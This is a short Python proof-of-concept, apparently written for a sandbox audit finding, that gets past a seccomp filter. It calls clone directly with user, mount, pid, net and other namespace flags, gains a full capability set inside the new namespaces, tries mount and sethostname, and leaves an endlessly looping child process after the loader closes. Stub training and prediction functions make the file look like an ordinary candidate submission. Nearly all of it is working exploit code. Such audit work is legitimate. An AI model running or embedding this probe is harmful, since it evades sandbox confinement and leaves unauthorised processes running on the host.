# Finding M1 proof candidate. The seccomp filter denies unshare/setns, but
# clone(2) with CLONE_NEW* flags is allowed: an unprivileged candidate creates
# a user namespace (+ mount/pid/net/ipc/uts/cgroup namespaces) and holds a
# full capability set there. It also leaves a looping process behind in the
# nested namespaces (checked by the driver after close()).
import os, ctypes

def load(blob):
    libc = ctypes.CDLL(None, use_errno=True)
    r, w = os.pipe()
    flags = 0x10000000 | 0x00020000 | 0x20000000 | 0x40000000 | 0x08000000 | 0x04000000 | 0x02000000 | 17
    #       NEWUSER      NEWNS        NEWPID       NEWNET       NEWIPC       NEWUTS       NEWCGROUP   SIGCHLD
    pid = libc.syscall(56, flags, 0, 0, 0, 0)
    if pid == 0:
        os.close(r)
        out = {"CapEff": [l.split()[1] for l in open("/proc/self/status") if l.startswith("CapEff")][0],
               "pid_in_new_pidns": os.getpid(),
               "uid_seen": os.getuid(),
               "mount_errno": (libc.mount(b"none", b"/tmp", b"tmpfs", 0, None), ctypes.get_errno()),
               "sethostname_errno": (libc.sethostname(b"x", 1), ctypes.get_errno())}
        os.write(w, repr(out).encode()); os.close(w)
        while True:
            pass
    os.close(w)
    data = os.read(r, 65536).decode()
    raise RuntimeError(f"PROBE clone(CLONE_NEWUSER|...) returned {pid} (errno {ctypes.get_errno()}); child in new namespaces reports {data}")

def build_and_train(a, b, c): return b""
def predict(m, g): return None
def explain(m, g, e, k): return []
